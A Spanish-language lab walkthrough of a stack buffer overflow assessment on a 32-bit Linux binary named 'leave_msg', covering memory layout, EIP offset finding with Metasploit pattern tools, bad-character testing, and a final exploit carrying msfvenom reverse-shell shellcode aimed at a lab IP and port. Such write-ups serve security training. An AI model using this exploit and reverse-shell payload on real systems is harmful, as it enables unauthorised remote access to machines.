# Skill Assessment Buffer Overflow Linux x86

Primero, el formato utilizado en esta práctica es el de Executable and Linking Format (ELF), soportado por la mayoría de las variantes de UNIX.

## La memoria.

Cuando el programa se manda llamar, las secciones son mapeadas en segmentos dentro del proceso, y estos segmentos se cargan en la memoria como son descritos en el ELF.

## Buffer

![image.png](image.png)

### .text

Contiene las instrucciones en ensamblador del programa

### .data

Las variables globales y estaticas que son explicitamente inicializadas por el programa

### .bss

Utilizado para segmentación de datos.

### Heap

Hogar de la memoria Heap. Esta area empieza desde el .bss y crece por si es necesario

### Stack

Tiene una estructura Last-in-First-Out, contiene los return addresses. parametros y, dependiendo del compilador, frame pointers.

# CPU REGISTERS

![image.png](image%201.png)

![image.png](image%202.png)

## Stack Frames

El stack empieza con una dirección mayor, y crece a menores. El Base Pointer (EBP/RBP) apunta a la base, o inicio, del stack en contraste al Stack Pointer (ESP), que apunta al tope.

# Tomando control del EIP.

Uno de los aspectos mas importantes del stack-based buffer overflwo es tomar control del EIP para decirle a donde saltar, y así ejecutar el codigo malicioso.

![image.png](image%203.png)

Si insertamos una gran candidad de  "`U`"s (hex "`55`") en un input, se puede ver como la información se sobreescribe en el EIP y ocaciona un SIGSEGV.

![image.png](image%204.png)

Si imaginamos el proceso, se vería así:

![image.png](image%205.png)

Tenemos que escribir datos hasta llegar al EIP, y esto nos permite decirle a que dirección saltar. Esto se logra determinando el Offset

## Determinando el Offset

El offset es utilizado para determinal cuantos bytes son necesarios para sobreescribir el buffer y cuando espacio se tiene para el shellcode final. Para ahorrar tiempo, se utiliza el Framework de Metasploit, este ofrece un script de Ruby que nos ayuda a determinar el numero de bytes para llegar al EIP.

![image.png](image%206.png)

Y se reemplazan las “U”s por lo anterior.

![image.png](image%207.png)

Con la nueva dirección, nuestro EIP, determinamos el pattern offset para calcular cuandos caracteres necesitamos para avanzar al EIP.

![image.png](image%208.png)

A esta cantidad le agregamos 4 bytes mas, en representación al EIP como tal. Al final, queda así

![image.png](image%209.png)

Posteriormente, se determina el tamaño de nuestro shellcode y tambien los bad_chars. 

A continuación se puede ver el proceso:

# Final Assessment

# Determine the file type of "leave_msg" binary and submit it as the answer.

Para determinar el tipo de archivo, se puede utilizar el comando “file” + nombre del archivo.

![image.png](image%2010.png)

### Es ELF-32

Algunas funciones no protegidas con:

strcpy, gets, sprintf, scanf, strcat, entre otras…

# How many bytes in total must be sent before reaching EIP?

Primero, ingresamos a gdb:

```bash
gdb -q leave_msg
```

Luego, se inspecciona el metodo main

```bash
disassemble main # o "disas main"
```

![image.png](image%2011.png)

La función main es “leavemsg” y se encuentra en la dirección 0x56555778

Para tomar control del EIP, se quizo empezar por los pasos que siguió la lectura. Sin embargo, se tuvo que aumentar la cantidad de bytes para ocacionar el SIGSEGV, en especifico pasó de 1200 a 2100

![image.png](image%2012.png)

Ahora, fuera de la vm, se utilizó metasploit para crear el “ruido” de 2100 bytes con:

```bash
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 2100
```

```bash
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2Bh3Bh4Bh5Bh6Bh7Bh8Bh9Bi0Bi1Bi2Bi3Bi4Bi5Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj6Bj7Bj8Bj9Bk0Bk1Bk2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9Bm0Bm1Bm2Bm3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn8Bn9Bo0Bo1Bo2Bo3Bo4Bo5Bo6Bo7Bo8Bo9Bp0Bp1Bp2Bp3Bp4Bp5Bp6Bp7Bp8Bp9Bq0Bq1Bq2Bq3Bq4Bq5Bq6Bq7Bq8Bq9Br0Br1Br2Br3Br4Br5Br6Br7Br8Br9Bs0Bs1Bs2Bs3Bs4Bs5Bs6Bs7Bs8Bs9Bt0Bt1Bt2Bt3Bt4Bt5Bt6Bt7Bt8Bt9Bu0Bu1Bu2Bu3Bu4Bu5Bu6Bu7Bu8Bu9Bv0Bv1Bv2Bv3Bv4Bv5Bv6Bv7Bv8Bv9Bw0Bw1Bw2Bw3Bw4Bw5Bw6Bw7Bw8Bw9Bx0Bx1Bx2Bx3Bx4Bx5Bx6Bx7Bx8Bx9By0By1By2By3By4By5By6By7By8By9Bz0Bz1Bz2Bz3Bz4Bz5Bz6Bz7Bz8Bz9Ca0Ca1Ca2Ca3Ca4Ca5Ca6Ca7Ca8Ca9Cb0Cb1Cb2Cb3Cb4Cb5Cb6Cb7Cb8Cb9Cc0Cc1Cc2Cc3Cc4Cc5Cc6Cc7Cc8Cc9Cd0Cd1Cd2Cd3Cd4Cd5Cd6Cd7Cd8Cd9Ce0Ce1Ce2Ce3Ce4Ce5Ce6Ce7Ce8Ce9Cf0Cf1Cf2Cf3Cf4Cf5Cf6Cf7Cf8Cf9Cg0Cg1Cg2Cg3Cg4Cg5Cg6Cg7Cg8Cg9Ch0Ch1Ch2Ch3Ch4Ch5Ch6Ch7Ch8Ch9Ci0Ci1Ci2Ci3Ci4Ci5Ci6Ci7Ci8Ci9Cj0Cj1Cj2Cj3Cj4Cj5Cj6Cj7Cj8Cj9Ck0Ck1Ck2Ck3Ck4Ck5Ck6Ck7Ck8Ck9Cl0Cl1Cl2Cl3Cl4Cl5Cl6Cl7Cl8Cl9Cm0Cm1Cm2Cm3Cm4Cm5Cm6Cm7Cm8Cm9Cn0Cn1Cn2Cn3Cn4Cn5Cn6Cn7Cn8Cn9Co0Co1Co2Co3Co4Co5Co6Co7Co8Co9Cp0Cp1Cp2Cp3Cp4Cp5Cp6Cp7Cp8Cp9Cq0Cq1Cq2Cq3Cq4Cq5Cq6Cq7Cq8Cq9Cr0Cr1Cr2Cr3Cr4Cr5Cr6Cr7Cr8Cr9
```

Con esto, hacemos print y vemos en que dirección nos deja que es 0x37714336:

![image.png](image%2013.png)

Ahora, se utilizó el comando siguiente para determinar con cuánto espacio contamos (en caracteres) para tomar el EIP, y fue 2060

```bash
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 0x37714336
```

![image.png](image%2014.png)

# Submit the size of the stack space after overwriting the EIP as the answer. (Format: 0x00000)

tras haber ocacionado el SIGSEGV, damos el comando “info proc all”, así se nos permite ver el espacio final

![image.png](image%2015.png)

# Read the file "/root/flag.txt" and submit the content as the answer.

Siguiendo con el procedimiento, se procedió a encontrar los bad chars para no incluirlos:

El comando utilizado fue

```bash
run $(python -c "print '\x55' * (2064 - 255 - 4) + '\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff' + '\x66'*4")
```

el 2064 viene del 2060 encontrado. 255 porque sabemos que universalmente e. \x00 lo toma como null y 4 por el EIP.

Creamos un breakpoint en leavemsg para analizar cuales son los badchars. Una vez pegado el código, nos lleva al breakpoint. Ahí es cuando se pone el siguiente codigo:

```bash
x/2000xb $esp+1500
```

De esta manera, vemos el stack para encontrar los bad chars.

![image.png](image%2016.png)

Podemos ver que los que hacen falta son:

```bash
x00\x09\x0a\x20
```

Con esto identificado, generamos nuestro reverse shell con msfvenom:

```bash
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.14.157 lport=31337 --platform linux --arch x86 --format c --bad-chars 'x00\x09\x0a\x20'
```

![image.png](image%2017.png)

Con el payload, vamos a hacer de nuevo el reconocimiento para ver la dirección en la que empieza. Ahora, el run se hace con

```bash
run $(python -c "print '\x55' * (2064 - 100 - 95 - 4) + '\x90' * 100 + '\xba\x21\x92\x14\xb9\xda\xcb\xd9\x74\x24\xf4\x5e\x33\xc9\xb1\x12\x83\xc6\x04\x31\x56\x0e\x03\x77\x9c\xf6\x4c\x46\x7b\x01\x4d\xfb\x38\xbd\xf8\xf9\x37\xa0\x4d\x9b\x8a\xa3\x3d\x3a\xa5\x9b\x8c\x3c\x8c\x9a\xf7\x54\x05\x57\x06\x39\x71\x65\x16\x3b\xeb\xe0\xf7\x0b\x8d\xa2\xa6\x38\xe1\x40\xc0\x5f\xc8\xc7\x80\xf7\xbd\xe8\x57\x6f\x2a\xd8\xb8\x0d\xc3\xaf\x24\x83\x40\x39\x4b\x93\x6c\xf4\x0c' + '\x66'* 4")
```

Al analizar el stack, se encontró que la dirección es 0xffffd730

![image.png](image%2018.png)

Esta dirección se voltea para el return address: x30\xd7\xff\xff. Por último, lo agregamos al final de nuestro código, sustituyendo el *'\x66'* 4:*

```bash
./leave_msg $(python -c "print '\x55' * (2064 - 100 - 95 - 4) + '\x90' * 100 + '\xbb\x38\xb3\x0e\xb1\xdb\xc1\xd9\x74\x24\xf4\x5a\x29\xc9\xb1\x12\x83\xc2\x04\x31\x5a\x0e\x03\x62\xbd\xec\x44\xa3\x1a\x07\x45\x90\xdf\xbb\xe0\x14\x69\xda\x45\x7e\xa4\x9d\x35\x27\x86\xa1\xf4\x57\xaf\xa4\xff\x3f\x3a\x5d\x0e\x22\x52\x63\x0e\x4d\xff\xea\xef\xdd\x99\xbc\xbe\x4e\xd5\x3e\xc8\x91\xd4\xc1\x98\x39\x89\xee\x6f\xd1\x3d\xde\xa0\x43\xd7\xa9\x5c\xd1\x74\x23\x43\x65\x71\xfe\x04' + '\x30\xd7\xff\xff'")
```

Al final, se empieza a escuchar por el puerto establecido. Al ejecutar lo anterior directo en la terminal, terminamos ganando acceso.